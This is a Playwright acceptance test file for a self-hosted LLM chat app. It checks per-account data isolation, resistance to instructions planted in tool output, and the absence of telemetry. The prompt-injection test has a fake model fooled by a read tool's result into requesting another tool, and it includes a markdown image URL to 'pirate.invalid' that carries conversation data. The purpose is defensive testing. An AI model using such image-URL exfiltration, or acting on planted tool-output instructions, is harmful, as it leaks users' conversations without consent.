import { expect, type Page } from "@playwright/test";
import { readFile } from "node:fs/promises";
import { ADMIN, ALICE, answers, change, chooseModel, logIn, send, test } from "./helpers.ts";

/** Final acceptance (step 71): isolation of every kind of data, traps hidden in what the model
 * reads, no telemetry. Runs after mvp.spec.ts, on the same installation (accounts, fake LLM,
 * MCP server « test », fake-tools with its tools on confirmation). */

test.describe.configure({ mode: "serial" });

const NOW = "2027-01-01T10:00:00Z";

/** An exported conversation with one of everything a conversation can hold. */
function exported(secret: string) {
  const message = { reasoning: null, provider_name: null, model: null, status: "complete", metadata: {} };
  const dates = { created_at: NOW, updated_at: NOW };
  return {
    llamatch_export_version: 3,
    exported_at: NOW,
    conversation: { title: `Conversation ${secret}`, ...dates, current_leaf_id: 2 },
    messages: [
      {
        ...message,
        ...dates,
        id: 1,
        parent_id: null,
        role: "user",
        content: `Question ${secret}`,
        attachments: [
          {
            filename: "note.txt",
            mime_type: "text/plain",
            size: secret.length,
            data_base64: Buffer.from(secret).toString("base64"),
          },
        ],
      },
      { ...message, ...dates, id: 2, parent_id: 1, role: "assistant", content: "Voici.\n\n[[artifact:art_abc123:v1]]" },
    ],
    artifacts: [
      {
        id: "art_abc123",
        type: "html",
        title: `Artefact ${secret}`,
        ...dates,
        versions: [{ number: 1, content: `<p>${secret}</p>`, author: "llm", message_id: 2, created_at: NOW }],
      },
    ],
  };
}

type Call = ["GET" | "POST" | "PUT" | "PATCH" | "DELETE", string, unknown?];

/** One of each kind of data for the user of this page: what reads it, what changes it. */
async function ownEverything(page: Page, secret: string) {
  const make = async (path: string, data: unknown) => {
    const response = await change(page, "POST", path, data);
    expect(response.status(), `${path} ${await response.text()}`).toBe(201);
    return (await response.json()) as { id: string; conversation_id: string };
  };
  const read = async (path: string) => (await page.request.get(`/api${path}`)).json();
  const [{ provider_id }] = (await read("/models")) as { provider_id: number }[];

  const workspace = (await make("/workspaces", { name: `Workspace ${secret}` })).id;
  const conversation = (await make(`/import?workspace_id=${workspace}`, exported(secret))).conversation_id;
  const [artifact] = (await read(`/conversations/${conversation}/artifacts`)) as { id: string }[];
  const { messages } = (await read(`/conversations/${conversation}`)) as {
    messages: { id: number; attachments: { id: number }[] }[];
  };
  const personaBody = { name: `Persona ${secret}`, provider_id, model: "fake-echo" };
  const persona = (await make("/personas", personaBody)).id;
  const commandBody = { name: secret.toLowerCase(), instructions: `Consigne ${secret}` };
  const command = (await make("/commands", commandBody)).id;
  const document = (
    await make(`/workspaces/${workspace}/documents`, {
      filename: `${secret}.txt`,
      data_base64: Buffer.from(`Document ${secret}`).toString("base64"),
    })
  ).id;

  const reads: Call[] = [
    ["GET", `/workspaces/${workspace}`],
    ["GET", `/workspaces/${workspace}/documents`],
    ["GET", `/workspaces/${workspace}/documents/settings`],
    ["GET", `/conversations?workspace_id=${workspace}`],
    ["GET", `/conversations/${conversation}`],
    ["GET", `/conversations/${conversation}/tree`],
    ["GET", `/conversations/${conversation}/export`],
    ["GET", `/conversations/${conversation}/artifacts`],
    ["GET", `/artifacts/${artifact.id}`],
    ["GET", `/artifacts/${artifact.id}/versions`],
    ["GET", `/attachments/${messages[0].attachments[0].id}`],
    ["GET", `/personas/${persona}`],
    ["GET", `/documents/${document}`],
  ];
  const changes: Call[] = [
    ["GET", `/workspaces/${workspace}/export`], // (409 for its owner while a document is read)
    ["PATCH", `/workspaces/${workspace}`, { name: "Pris" }],
    ["POST", `/workspaces/${workspace}/documents/page`, { url: "https://exemple.invalid/" }],
    ["POST", `/import?workspace_id=${workspace}`, exported("intrus")],
    ["PATCH", `/conversations/${conversation}`, { title: "Pris", pinned: true }],
    ["POST", `/conversations/${conversation}/duplicate`, { message_id: messages[0].id }],
    ["POST", `/conversations/${conversation}/messages`, { content: "a", provider_id, model: "fake-echo" }],
    ["POST", `/messages/${messages[1].id}/regenerate`, { provider_id, model: "fake-echo" }],
    ["POST", `/artifacts/${artifact.id}/versions`, { content: "<p>Pris</p>" }],
    ["PUT", `/personas/${persona}`, personaBody],
    ["PUT", `/commands/${command}`, commandBody],
    ["DELETE", `/documents/${document}`],
    ["DELETE", `/commands/${command}`],
    ["DELETE", `/personas/${persona}`],
    ["DELETE", `/conversations/${conversation}`],
    ["DELETE", `/workspaces/${workspace}`],
  ];
  return { secret, conversation, reads, changes };
}

test("isolation : aucun type de donnée n'est visible d'un autre compte (étape 71)", async ({ page, browser }) => {
  const other = await browser.newContext();
  const alicePage = await other.newPage();
  await logIn(page, ADMIN);
  await logIn(alicePage, ALICE);
  const sides = [
    { page, data: await ownEverything(page, "Secretcamille") },
    { page: alicePage, data: await ownEverything(alicePage, "Secretalice") },
  ];
  // Each tries everything of the other — the administrator has no privilege over Alice's data.
  for (const [me, them] of [sides, [...sides].reverse()]) {
    for (const [method, path, body] of [...them.data.reads, ...them.data.changes]) {
      const response = await call(me.page, method, path, body);
      expect(response.status(), `${method} ${path}`).toBe(404);
      expect(await response.text()).not.toContain(them.data.secret);
    }
    for (const list of ["/workspaces", "/conversations", "/personas", "/commands"]) {
      const seen = (await (await me.page.request.get(`/api${list}`)).text()).toLowerCase();
      expect(seen, list).not.toContain(them.data.secret.toLowerCase());
      expect(seen, list).toContain(me.data.secret.toLowerCase());
    }
    const search = async (query: string) => (await change(me.page, "POST", "/search", { query })).json();
    expect(await search(them.data.secret)).toEqual([]);
    expect(await search(me.data.secret)).toHaveLength(1);
    await me.page.goto(`/c/${them.data.conversation}`);
    await expect(me.page.getByText(/introuvable/i).first()).toBeVisible();
  }
  // Nothing was touched: each still reads all of their own.
  for (const { page: owner, data } of sides)
    for (const [, path] of data.reads) expect((await owner.request.get(`/api${path}`)).status(), path).toBe(200);
  await other.close();
});

function call(page: Page, method: Call[0], path: string, body?: unknown) {
  return method === "GET" ? page.request.get(`/api${path}`) : change(page, method, path, body);
}

test("consignes piégées : rien ne s'exécute sans autorisation (étape 71)", async ({ page }) => {
  await logIn(page, ADMIN);
  // A tool that reads is trusted; the model is then fooled by what it returns.
  const trusted = await change(page, "PUT", "/admin/tools/mcp_test_read_page", { mode: "auto" });
  expect(trusted.ok()).toBe(true);
  await chooseModel(page, "fake-tools");
  await send(page, "#docile #outil mcp_test_read_page {}");
  const answer = answers(page).last();
  await expect(answer.getByRole("button", { name: /^Outil mcp_test_read_page réussi/ })).toBeVisible();
  await expect(answer.getByRole("button", { name: /^Outil calculator autorisation demandée/ })).toBeVisible();
  await expect(answer).not.toContainText("1337");
  await answer.getByRole("button", { name: "Refuser" }).click();
  await expect(answer.getByRole("button", { name: /^Outil calculator refusé/ })).toBeVisible();
  await expect(answer).not.toContainText("1337");
  await expect(page.getByRole("button", { name: "Arrêter" })).toHaveCount(0);

  // The other way out: an image whose address carries the conversation. Never loaded (checked
  // for every scenario, see helpers.ts), shown as a link.
  await chooseModel(page, "fake-echo");
  await send(page, "![vol](https://pirate.invalid/image.png?d=secret)");
  const leak = answers(page).last();
  await expect(leak.getByRole("link", { name: /pirate\.invalid/ })).toBeVisible();
  await expect(leak.locator("img[src^='http']")).toHaveCount(0);
  await change(page, "PUT", "/admin/tools/mcp_test_read_page", { mode: "confirm" });
});

// Keep it last: it looks back on everything the installation did since it started.
test("aucune télémétrie : Llamatch ne contacte que les adresses configurées (étape 71)", async ({ page }) => {
  const reached = async () =>
    (await readFile("results/network.jsonl", "utf8"))
      .split("\n")
      .filter(Boolean)
      .map((line) => JSON.parse(line) as { kind: string; address: string; port: number });
  const show = (found: { kind: string; address: string; port: number }[]) =>
    found.map((d) => `${d.kind} ${d.address} ${d.port}`);

  // Configured: the fake LLM and the MCP server; port 1 is the wrong address tried in step 50's
  // scenario. 3100 is Llamatch itself (its health check).
  const configured = [9998, 9995, 1, 3100];
  const local = /^(127\.0\.0\.1|::1)$/;
  const before = await reached();
  expect(before.some((d) => d.port === 9998)).toBe(true); // the watch does work
  expect(show(before.filter((d) => d.kind !== "tcp" || !local.test(d.address) || !configured.includes(d.port)))).toEqual(
    [],
  );

  // The proof that it would have been seen: an address and a name configured on purpose.
  await logIn(page, ADMIN);
  for (const [name, address] of [
    ["adresse", "http://192.0.2.1:81/v1"],
    ["nom", "http://temoin.invalid/v1"],
  ]) {
    const created = await change(page, "POST", "/admin/providers", { name: `Témoin ${name}`, base_url: address });
    expect(created.status()).toBe(201);
    const { id } = (await created.json()) as { id: number };
    void change(page, "POST", `/admin/providers/${id}/test`).catch(() => undefined);
  }
  await expect.poll(async () => show(await reached())).toContain("tcp 192.0.2.1 81");
  await expect.poll(async () => (await reached()).some((d) => d.kind === "udp")).toBe(true);
});
